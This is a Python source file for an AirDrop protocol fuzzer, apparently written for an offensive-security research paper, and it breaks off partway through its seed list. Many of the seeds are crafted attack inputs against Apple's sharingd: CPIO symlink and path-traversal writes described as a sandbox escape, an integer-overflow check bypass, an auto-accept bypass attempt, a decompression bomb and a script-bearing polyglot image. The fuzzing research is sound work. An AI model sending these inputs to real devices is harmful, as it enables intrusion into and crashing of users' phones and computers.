#!/usr/bin/env python3
# ============================================================================
# Paper:   Protocol Prying: Systematic Vulnerability Research in the Apple
#          AirDrop and Android Quick Share Proximity Transfer Protocols
# Venue:   WOOT'26 (20th USENIX WOOT Conference on Offensive Technologies)
# Authors: Arash Ale Ebrahim, Nils Ole Tippenhauer
# ============================================================================
"""
AirFuzz — Coverage-guided protocol fuzzer for Apple AirDrop.

Main fuzzer loop with AFL-style coverage feedback:
  1. Pick seed from corpus (AFLFast scheduling)
  2. Select protocol layer to mutate
  3. Apply mutation(s)
  4. Execute against target (with Frida Stalker coverage)
  5. If new coverage → add to corpus
  6. Detect crashes/hangs → save to output
  7. Optional: replay on iOS for differential analysis

Usage:
  # macOS local fuzzing (instrumented via Frida Stalker)
  sudo python3 -m airfuzz --mode local

  # iOS remote fuzzing (black-box over AWDL)
  python3 -m airfuzz --mode remote --target fe80::2075:20ff:fe1a:9ed8

  # Differential: macOS (coverage) + iOS (black-box)
  sudo python3 -m airfuzz --mode differential --target fe80::2075:20ff:fe1a:9ed8

  # Resume from previous run
  sudo python3 -m airfuzz --mode local --resume ./airfuzz_output
"""

from __future__ import annotations

import argparse
import copy
import json
import os
import plistlib
import random
import signal
import struct
import sys
import time
from pathlib import Path
from typing import Optional

# Increase recursion limit for deeply nested mutation structures
sys.setrecursionlimit(2000)

from .core.coverage import Bitmap, VirginMap
from .core.corpus import Corpus, CorpusEntry, AirDropInput
from .core.scheduler import Scheduler, Strategy
from .protocol.encoder import (
    make_discover_plist, make_ask_plist, encode_plist,
    build_cpio, dvzip_compress,
)
from .protocol.decoder import Outcome
from .mutators.plist_mutator import PlistMutator
from .mutators.cpio_mutator import CPIOMutator
from .mutators.dvzip_mutator import DVZipMutator
from .mutators.http_mutator import HTTPMutator
from .mutators.havoc import HavocMutator, AIRDROP_DICT
from .mutators.bplist_mutator import BplistMutator
from .mutators.der_mutator import DERMutator
from .mutators.xpc_mutator import XPCMutator
from .mutators.memcorrupt import MemCorruptMutator


# ─── Helpers ─────────────────────────────────────────────────

def _chunked_encode(data: bytes) -> bytes:
    """Encode data as HTTP chunked transfer encoding."""
    chunk_size = len(data)
    return f"{chunk_size:x}\r\n".encode() + data + b"\r\n0\r\n\r\n"


# ─── Seed Generation ─────────────────────────────────────────

def generate_seeds() -> list[AirDropInput]:
    """Generate initial seed corpus covering AirDrop endpoints.
    
    Comprehensive coverage across Discover, Ask, Upload, and edge cases.
    Each seed targets a distinct code path in sharingd's handlers.
    """
    import uuid as _uuid
    seeds = []

    # ── Discover seeds (stateless, fast — primary surface) ────

    # 1. Empty plist — baseline
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={},
        origin="seed",
    ))

    # 2. Minimal valid Discover
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
        },
        origin="seed",
    ))

    # 3. Full valid Discover with all standard fields
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "AirFuzz-Mac",
            "SenderModelName": "MacBookPro18,3",
            "SenderID": "00000000-0000-0000-0000-000000000000",
            "BundleID": "com.apple.finder",
            "SenderRecordData": b"\x00" * 32,
            "SenderCapabilities": 1,
        },
        origin="seed",
    ))

    # 4. Discover with validation hash (RecordData is a DER cert)
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "iPhone",
            "SenderModelName": "iPhone15,3",
            "SenderID": str(_uuid.uuid4()).upper(),
            "SenderRecordData": b"\x30\x82\x01\x00" + b"\x00" * 260,  # DER-like
        },
        origin="seed",
    ))

    # 5. Discover with binary data in various fields
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "\x00" * 10,
            "SenderRecordData": b"\xff" * 100,
            "SenderCapabilities": 0xFFFFFFFF,
        },
        origin="seed",
    ))

    # 6. Discover with long strings (buffer handling)
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "A" * 4096,
            "SenderModelName": "B" * 2048,
            "BundleID": "com." + "x" * 1000,
        },
        origin="seed",
    ))

    # ── Ask seeds (triggers file offer handler) ───────────────

    # 7. Standard Ask — small text file
    ask_plist, tid1 = make_ask_plist("test.txt", 12)
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data=ask_plist,
        origin="seed",
    ))

    # 8. Ask with large file metadata
    ask_plist2, tid2 = make_ask_plist("photo.heic", 50_000_000)
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data=ask_plist2,
        origin="seed",
    ))

    # 9. Ask with multiple files
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "SenderModelName": "MacBook Pro",
            "SenderID": "486ac2a94ac6",
            "ConvertMediaFormats": False,
            "Files": [
                {
                    "FileName": "doc1.pdf",
                    "FileType": "com.adobe.pdf",
                    "FileSize": 1024,
                    "FileBomPath": "./doc1.pdf",
                    "FileIsDirectory": False,
                },
                {
                    "FileName": "img.png",
                    "FileType": "public.png",
                    "FileSize": 65536,
                    "FileBomPath": "./img.png",
                    "FileIsDirectory": False,
                },
            ],
            "Items": [],
        },
        origin="seed",
    ))

    # 10. Ask with directory transfer
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "Files": [{
                "FileName": "Documents",
                "FileType": "public.folder",
                "FileSize": 0,
                "FileBomPath": "./Documents",
                "FileIsDirectory": True,
            }],
            "Items": [],
        },
        origin="seed",
    ))

    # 11. Ask with URL transfer type
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"url": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.mobilesafari",
            "SenderModelName": "iPhone15,3",
            "Items": [{"url": "https://example.com"}],
            "Files": [],
        },
        origin="seed",
    ))

    # ── Upload seeds (CPIO + DVZip — richest attack surface) ──

    # 12. Upload with small text file
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="test.txt",
        file_content=b"hello world\n",
        origin="seed",
    ))

    # 13. Upload with HEIF image magic
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="image.heic",
        file_content=b"\x00\x00\x00\x1cftypmif1" + b"\x00" * 100,
        origin="seed",
    ))

    # 14. Upload with PDF magic
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="document.pdf",
        file_content=b"%PDF-1.7\n1 0 obj\n<<>>\nendobj\nxref\n0 0\ntrailer\n<<>>\nstartxref\n0\n%%EOF\n",
        origin="seed",
    ))

    # 15. Upload with PNG magic
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="photo.png",
        file_content=b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x02\x00\x00\x00\x90wS\xde",
        origin="seed",
    ))

    # 16. Upload with vCard (contact sharing)
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="contact.vcf",
        file_content=b"BEGIN:VCARD\r\nVERSION:3.0\r\nFN:Test User\r\nEND:VCARD\r\n",
        origin="seed",
    ))

    # 17. Upload with empty file (edge case)
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="empty.dat",
        file_content=b"",
        origin="seed",
    ))

    # 18. Upload with larger file (exercises DVZip chunking)
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="data.bin",
        file_content=bytes(range(256)) * 8,  # 2KB repetitive data
        origin="seed",
    ))

    # ── Error/edge case seeds ─────────────────────────────────

    # 19. Unknown endpoint
    seeds.append(AirDropInput(
        endpoint="NotExist",
        plist_data={"test": True},
        origin="seed",
    ))

    # 20. Raw malformed HTTP (no valid headers)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=b"GARBAGE\r\n\r\n",
        origin="seed",
    ))

    # ── Deep attack surface seeds ─────────────────────────────

    # 21. Discover with realistic DER certificate (triggers SFAppleIDParse)
    # ASN.1 SEQUENCE(SEQUENCE(INTEGER(version)...))
    der_cert = (
        b"\x30\x82\x02\x00"          # SEQUENCE, 512 bytes
        b"\x30\x82\x01\xe8"          # SEQUENCE (TBSCertificate)
        b"\xa0\x03\x02\x01\x02"      # version v3
        b"\x02\x08" + b"\x01" * 8 +  # serial number
        b"\x30\x0d\x06\x09"          # AlgorithmIdentifier
        b"\x2a\x86\x48\x86\xf7\x0d\x01\x01\x0b"  # sha256WithRSA
        b"\x05\x00"                   # NULL params
        b"\x30\x1a"                   # Issuer
        b"\x31\x18\x30\x16\x06\x03\x55\x04\x03"  # CN=
        b"\x0c\x0fApple Root CA"      # UTF8String
    )
    der_cert += b"\x00" * (512 - len(der_cert) + 4)  # pad to stated size
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "iPhone",
            "SenderID": "AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE",
            "SenderRecordData": der_cert,
            "SenderCapabilities": 1,
        },
        origin="seed",
    ))

    # 22. Discover with truncated DER (trigger parse error paths)
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "Mac",
            "SenderRecordData": b"\x30\x82\x10\x00" + b"\x41" * 50,  # claims 4096b, only 50
        },
        origin="seed",
    ))

    # 23. Ask with TotalBytesKey integer overflow (P0 target)
    # thereIsEnoughFreeSpace: totalBytes + 0x1400000 can overflow
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "SenderModelName": "MacBook Pro",
            "SenderID": "486ac2a94ac6",
            "ConvertMediaFormats": False,
            "TotalBytes": 0xFFFFFFFFFEC00000,  # + 0x1400000 = 0, bypasses check
            "Files": [{
                "FileName": "overflow.bin",
                "FileType": "public.data",
                "FileSize": 0xFFFFFFFFFEC00000,
                "FileBomPath": "./overflow.bin",
                "FileIsDirectory": False,
            }],
            "Items": [],
        },
        origin="seed",
    ))

    # 24. Ask with SenderIsMe=True (auto-accept bypass attempt)
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "SenderModelName": "MacBook Pro",
            "SenderID": "486ac2a94ac6",
            "SenderIsMe": True,
            "ConvertMediaFormats": False,
            "Files": [{
                "FileName": "selftest.txt",
                "FileType": "public.data",
                "FileSize": 12,
                "FileBomPath": "./selftest.txt",
                "FileIsDirectory": False,
            }],
            "Items": [],
        },
        origin="seed",
    ))

    # 25. Ask with corrupted icon data (trigger image decoder)
    tid = str(_uuid.uuid4()).upper()
    # PNG header + corrupted IHDR + oversized zTXt chunk
    bad_png = (
        b"\x89PNG\r\n\x1a\n"
        b"\x00\x00\x00\rIHDR"
        b"\xff\xff\xff\xff"   # width = 4GB
        b"\xff\xff\xff\xff"   # height = 4GB
        b"\x08\x06\x00\x00\x00"
        b"\x00\x00\x00\x00"  # bad CRC
        b"\x00\x00\x10\x00zTXt"   # 4KB text chunk
    ) + b"\x41" * 4096
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "FileIcon": bad_png,
            "SmallFileIcon": bad_png,
            "Files": [{
                "FileName": "icon_test.png",
                "FileType": "public.png",
                "FileSize": 100,
                "FileBomPath": "./icon_test.png",
                "FileIsDirectory": False,
            }],
            "Items": [],
        },
        origin="seed",
    ))

    # 26. Ask with ConvertMediaFormats=True (exercises codec paths)
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "ConvertMediaFormats": True,
            "SenderModelName": "iPhone15,3",
            "Files": [{
                "FileName": "video.mov",
                "FileType": "com.apple.quicktime-movie",
                "FileSize": 1048576,
                "FileBomPath": "./video.mov",
                "FileIsDirectory": False,
                "ShouldConvertMediaFormats": True,
            }],
            "Items": [],
        },
        origin="seed",
    ))

    # 27. Upload with CPIO symlink attack (P0 — sandbox escape)
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="payload.txt",
        file_content=b"pwned\n",
        cpio_entries=[
            (".", b"", 0o40755),
            ("./link", b"/tmp", 0o120777),          # symlink to /tmp
            ("./link/pwned.txt", b"escaped!\n", 0o100644),  # write through symlink
        ],
        origin="seed",
    ))

    # 28. Upload with deep path traversal
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="payload.txt",
        file_content=b"traversal\n",
        cpio_entries=[
            (".", b"", 0o40755),
            ("../../../tmp/airdrop_pwned", b"GOT_HERE\n", 0o100644),
        ],
        origin="seed",
    ))

    # 29. Upload with CPIO filesize mismatch (buffer overread)
    # Build raw CPIO with stated size >> actual data
    import struct as _struct
    def _raw_odc(name, data, mode, fsize_override=None):
        nb = name.encode() + b"\x00"
        fsz = fsize_override if fsize_override is not None else len(data)
        return (
            b"070707"
            + b"%06o" % 0 + b"%06o" % 1 + b"%06o" % mode
            + b"%06o" % 501 + b"%06o" % 20 + b"%06o" % 1
            + b"%06o" % 0 + b"%011o" % 0
            + b"%06o" % len(nb) + b"%011o" % fsz
        ) + nb + data

    raw_cpio = (
        _raw_odc(".", b"", 0o40755)
        + _raw_odc("./overflow.txt", b"short", 0o100644, fsize_override=0xFFFFFF)
        + _raw_odc("TRAILER!!!", b"", 0, fsize_override=0)
    )
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="overflow.txt",
        file_content=b"short",
        dvzip_raw=dvzip_compress(raw_cpio),
        origin="seed",
    ))

    # 30. Raw corrupted bplist for Discover (trigger CFPropertyList crash)
    corrupt_bplist = bytearray(plistlib.dumps(
        {"SenderComputerName": "Mac", "SenderID": "test"},
        fmt=plistlib.FMT_BINARY
    ))
    # Corrupt trailer: set num_objects to huge value
    if len(corrupt_bplist) >= 32:
        _struct.pack_into(">Q", corrupt_bplist, len(corrupt_bplist) - 24, 0x7FFFFFFFFFFFFFFF)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Content-Length: " + str(len(corrupt_bplist)).encode() + b"\r\n"
            b"Connection: close\r\n"
            b"\r\n"
        ) + bytes(corrupt_bplist),
        origin="seed",
    ))

    # 31. Upload with decompression bomb (small compressed → huge decompressed)
    import zlib as _zlib
    bomb_data = b"\x00" * (1 * 1024 * 1024)  # 1MB of zeros (compresses to ~1KB)
    bomb_compressed = _zlib.compress(bomb_data, 9)
    bomb_dvzip = _struct.pack(">I", len(bomb_compressed)) + bomb_compressed
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="bomb.dat",
        file_content=bomb_data[:100],
        dvzip_raw=bomb_dvzip,
        origin="seed",
    ))

    # 32. Ask with Photos asset bundle (special handling path)
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.Photos",
            "ConvertMediaFormats": False,
            "Files": [{
                "FileName": "Photos.photoslibrary",
                "FileType": "com.apple.photos.library",
                "FileSize": 1048576,
                "FileBomPath": "./Photos.photoslibrary",
                "FileIsDirectory": True,
            }],
            "Items": [],
        },
        origin="seed",
    ))

    # ── V6: RE-targeted seeds ────────────────────────────────

    # 33. Discover with structurally valid X.509 cert (exercises SFAppleIDParse)
    from .mutators.der_mutator import _build_valid_x509
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "iPhone",
            "SenderID": "AA-BB-CC-DD-EE-FF",
            "SenderRecordData": _build_valid_x509(),
            "SenderCapabilities": 1,
        },
        origin="seed",
    ))

    # 34. Discover with DER claiming huge size (~1MB threshold where HTTP 500 triggered)
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "iPhone",
            "SenderID": "11-22-33-44-55-66",
            "SenderRecordData": (
                b"\x30\x84\x00\x10\x00\x00"  # SEQUENCE claiming 1,048,576 bytes
                + b"\x30\x82\x01\x00" + b"\x00" * 260
            ),
            "SenderCapabilities": 1,
        },
        origin="seed",
    ))

    # 35. Discover as XML plist (CFPropertyListCreateWithData flag=0)
    xml_discover = (
        b'<?xml version="1.0" encoding="UTF-8"?>\n'
        b'<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" '
        b'"http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n'
        b'<plist version="1.0">\n<dict>\n'
        b'  <key>SenderComputerName</key>\n  <string>Mac</string>\n'
        b'  <key>BundleID</key>\n  <string>com.apple.finder</string>\n'
        b'</dict>\n</plist>'
    )
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Content-Length: " + str(len(xml_discover)).encode() + b"\r\n"
            b"Connection: close\r\n"
            b"\r\n"
        ) + xml_discover,
        origin="seed",
    ))

    # 36. Ask with FileIsDirectory=True + FileSize=1MB (semantic conflict)
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "ConvertMediaFormats": False,
            "Files": [{
                "FileName": "Docs",
                "FileType": "public.folder",
                "FileSize": 1048576,
                "FileBomPath": "./Docs",
                "FileIsDirectory": True,
            }],
            "Items": [],
            "TotalBytes": -1,
        },
        origin="seed",
    ))

    # 37. Ask with negative TotalBytes (integer overflow in free space check)
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "SenderModelName": "MacBook Pro",
            "SenderID": "486ac2a94ac6",
            "ConvertMediaFormats": False,
            "TotalBytes": -0x7FFFFFFFFFFFFFFF,
            "Files": [{
                "FileName": "neg.bin",
                "FileType": "public.data",
                "FileSize": 12,
                "FileBomPath": "./neg.bin",
                "FileIsDirectory": False,
            }],
            "Items": [],
        },
        origin="seed",
    ))

    # 38. Upload with CPIO namesize=0 (V6: namesize desync)
    import struct as _struct
    def _raw_odc_ns(name, data, mode, namesize_override=None, filesize_override=None):
        nb = name.encode("utf-8") + b"\x00" if isinstance(name, str) else name + b"\x00"
        ns = namesize_override if namesize_override is not None else len(nb)
        fs = filesize_override if filesize_override is not None else len(data)
        now = int(time.time())
        return (
            b"070707"
            + b"%06o" % 0 + b"%06o" % 1 + b"%06o" % mode
            + b"%06o" % 501 + b"%06o" % 20 + b"%06o" % 1
            + b"%06o" % 0 + b"%011o" % now
            + b"%06o" % (ns & 0o777777) + b"%011o" % (fs & 0o77777777777)
        ) + nb + data

    raw_cpio_ns = (
        _raw_odc_ns(".", b"", 0o40755)
        + _raw_odc_ns("./test.txt", b"hello\n", 0o100644, namesize_override=0)
        + _raw_odc_ns("TRAILER!!!", b"", 0, namesize_override=11)
    )
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="test.txt",
        file_content=b"hello\n",
        dvzip_raw=dvzip_compress(raw_cpio_ns),
        origin="seed",
    ))

    # 39. Upload with CPIO hardlink attack (two entries sharing same inode)
    now_ts = int(time.time())
    def _odc_seed(name_bytes, data, mode, ino, nlink=1):
        return (
            b"070707" + b"%06o" % 0 + b"%06o" % ino + b"%06o" % mode
            + b"%06o" % 501 + b"%06o" % 20 + b"%06o" % nlink
            + b"%06o" % 0 + b"%011o" % now_ts
            + b"%06o" % len(name_bytes) + b"%011o" % len(data)
        ) + name_bytes + data

    raw_hardlink_cpio = (
        _odc_seed(b".\x00", b"", 0o40755, 1, 3)
        + _odc_seed(b"./original.txt\x00", b"real data\n", 0o100644, 42, 2)
        + _odc_seed(b"./hardlink.txt\x00", b"", 0o100644, 42, 2)  # same ino
        + _odc_seed(b"TRAILER!!!\x00", b"", 0, 0)
    )
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="original.txt",
        file_content=b"real data\n",
        dvzip_raw=dvzip_compress(raw_hardlink_cpio),
        origin="seed",
    ))

    # 40. Upload with DVZip signed int confusion (0xFFFFFFFF chunk length)
    # RE confirmed: signed/unsigned confusion in DVZip chunk parsing
    import zlib as _zlib2
    sample_cpio = build_cpio("test.txt", b"dvzip_confusion\n")
    sample_compressed = _zlib2.compress(sample_cpio, 6)
    dvzip_confused = _struct.pack(">I", 0xFFFFFFFF) + sample_compressed
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="test.txt",
        file_content=b"dvzip_confusion\n",
        dvzip_raw=dvzip_confused,
        origin="seed",
    ))

    # 41. Upload with DVZip 0x80000000 chunk length (INT32_MIN as unsigned)
    dvzip_int32min = _struct.pack(">I", 0x80000000) + sample_compressed
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="test.txt",
        file_content=b"int32min_test\n",
        dvzip_raw=dvzip_int32min,
        origin="seed",
    ))

    # 42. Ask with huge FileIcon (no image validation confirmed by RE)
    tid = str(_uuid.uuid4()).upper()
    # Polyglot JPEG/HTML — RE confirmed V-POLY crashes sharingd
    polyglot_jpeg = (
        b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
        b"\xff\xfe"  # COM marker
        + _struct.pack(">H", 200)  # comment length
        + b"<html><script>alert(1)</script></html>" + b"\x00" * 160
        + b"\xff\xd9"  # EOI
    )
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "FileIcon": polyglot_jpeg,
            "SmallFileIcon": polyglot_jpeg,
            "Files": [{
                "FileName": "poly.jpg",
                "FileType": "public.jpeg",
                "FileSize": 100,
                "FileBomPath": "./poly.jpg",
                "FileIsDirectory": False,
            }],
            "Items": [],
        },
        origin="seed",
    ))

    # 43. Discover with deeply nested DER (stack overflow potential)
    # Build iteratively to avoid Python recursion limit on deepcopy
    inner = b"\x05\x00"  # NULL
    for _ in range(100):  # 100 levels of nesting (enough for stack overflow in C)
        if len(inner) < 127:
            inner = b"\x30" + bytes([len(inner)]) + inner
        else:
            inner = b"\x30\x82" + _struct.pack(">H", len(inner)) + inner
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "iPhone",
            "SenderRecordData": inner,
            "SenderCapabilities": 1,
        },
        origin="seed",
    ))

    # ── V10: New seeds targeting missing fields/paths ────────

    # 44. Discover with SenderPseudonym + SenderPushToken (identity resolution)
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "iPhone",
            "SenderID": str(_uuid.uuid4()).upper(),
            "SenderModelName": "iPhone16,2",
            "BundleID": "com.apple.finder",
            "SenderPseudonym": b"\x01\x02\x03\x04" + os.urandom(28),
            "SenderPushToken": b"\xAB\xCD" + os.urandom(30),
            "SenderCapabilities": 3,
            "SenderNode": "node-" + str(_uuid.uuid4())[:8],
        },
        origin="seed",
    ))

    # 45. Ask with SenderIdentityAuthTag (authentication path)
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "SenderModelName": "MacBook Pro",
            "SenderID": "486ac2a94ac6",
            "SenderIdentityAuthTag": os.urandom(32),
            "SenderPseudonym": os.urandom(32),
            "ConvertMediaFormats": False,
            "Files": [{
                "FileName": "auth_test.txt",
                "FileType": "public.data",
                "FileSize": 12,
                "FileBomPath": "./auth_test.txt",
                "FileIsDirectory": False,
            }],
            "Items": [],
        },
        origin="seed",
    ))

    # 46. HTTP Expect: 100-continue (triggers oneHundredContinue: handler)
    from .protocol.encoder import build_http_request, encode_plist as _ep
    body_100 = _ep({"SenderComputerName": "Mac", "BundleID": "com.apple.finder"})
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=build_http_request(
            "POST", "/Discover", body_100,
            extra_headers={"Expect": "100-continue"},
            chunked=False,
        ),
        origin="seed",
    ))

    # 47. Upload with CPIO newc format (070701 vs odc 070707)
    def _newc_entry(name, data, mode, ino=1):
        """Build one CPIO newc (070701) entry with 4-byte alignment."""
        nb = (name.encode("utf-8") if isinstance(name, str) else name) + b"\x00"
        hdr = (
            b"070701"
            + b"%08x" % ino + b"%08x" % mode
            + b"%08x" % 501 + b"%08x" % 20  # uid, gid
            + b"%08x" % 1   # nlink
            + b"%08x" % int(time.time())  # mtime
            + b"%08x" % len(data)  # filesize
            + b"%08x" % 0 + b"%08x" % 0  # devmajor, devminor
            + b"%08x" % 0 + b"%08x" % 0  # rdevmajor, rdevminor
            + b"%08x" % len(nb)  # namesize
            + b"%08x" % 0  # check
        )
        # Align name + header to 4 bytes
        hdr_name = hdr + nb
        name_pad = (4 - (len(hdr_name) % 4)) % 4
        hdr_name += b"\x00" * name_pad
        # Align data to 4 bytes
        data_pad = (4 - (len(data) % 4)) % 4 if data else 0
        return hdr_name + data + b"\x00" * data_pad

    newc_cpio = (
        _newc_entry(".", b"", 0o40755, ino=1)
        + _newc_entry("./newc_test.txt", b"newc format test\n", 0o100644, ino=2)
        + _newc_entry("TRAILER!!!", b"", 0, ino=0)
    )
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="newc_test.txt",
        file_content=b"newc format test\n",
        dvzip_raw=dvzip_compress(newc_cpio),
        origin="seed",
    ))

    # 48. Upload with mixed Content-Type header (dispatch confusion)
    cpio_data = build_cpio("mixed.txt", b"content-type test\n")
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="mixed.txt",
        file_content=b"content-type test\n",
        raw_bytes=build_http_request(
            "POST", "/Upload", cpio_data,
            content_type="application/x-cpio",  # non-dvzip Content-Type
            chunked=True,
        ),
        origin="seed",
    ))

    # 49. Ask with Classroom destination field (special handling path)
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Teacher Mac",
            "BundleID": "com.apple.classroom",
            "SenderModelName": "Mac16,8",
            "SenderID": "AABBCCDDEEFF",
            "ReceiverClassroomDestination": True,
            "ConvertMediaFormats": False,
            "Files": [{
                "FileName": "handout.pdf",
                "FileType": "com.adobe.pdf",
                "FileSize": 4096,
                "FileBomPath": "./handout.pdf",
                "FileIsDirectory": False,
            }],
            "Items": [],
        },
        origin="seed",
    ))

    # 50. Discover with oversized URL query parameter (URL parsing stress)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover?" + b"A" * 8000 + b" HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Content-Length: 0\r\n"
            b"Connection: close\r\n"
            b"\r\n"
        ),
        origin="seed",
    ))

    # 51. Ask with zero-length Files array (boundary condition)
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "Files": [],
            "Items": [],
            "TotalBytes": 0,
        },
        origin="seed",
    ))

    # 52. Upload with CPIO double-free potential (same file, two entries, different content)
    seeds.append(AirDropInput(
        endpoint="Upload",
        filename="dupe.txt",
        file_content=b"first version\n",
        cpio_entries=[
            (".", b"", 0o40755),
            ("./dupe.txt", b"first version\n", 0o100644),
            ("./dupe.txt", b"SECOND VERSION\n", 0o100644),  # duplicate name
        ],
        origin="seed",
    ))

    # ── V11: New high-impact seeds ────────────────────────────

    # 53. Cancel endpoint — exercises transfer cancellation/cleanup
    tid = str(_uuid.uuid4()).upper()
    seeds.append(AirDropInput(
        endpoint="Cancel",
        plist_data={
            "TransferID": {"id": tid},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
        },
        origin="seed",
    ))

    # 54. Cancel with bogus TransferID (UAF: cancel non-existent transfer)
    seeds.append(AirDropInput(
        endpoint="Cancel",
        plist_data={
            "TransferID": {"id": "00000000-0000-0000-0000-000000000000"},
        },
        origin="seed",
    ))

    # 55. MediaCapabilities endpoint — media format negotiation
    seeds.append(AirDropInput(
        endpoint="MediaCapabilities",
        plist_data={
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "SenderModelName": "iPhone16,2",
            "MediaCapabilities": {
                "SupportsHEIF": True,
                "SupportsHEVC": True,
                "SupportsLivePhotos": True,
                "SupportsRAW": False,
                "SupportsCinematic": True,
            },
        },
        origin="seed",
    ))

    # 56. Discover with FULL identity chain (all auth fields set)
    # This primes the SFAppleID validation path deeper than individual fields
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "iPhone",
            "SenderID": str(_uuid.uuid4()).upper(),
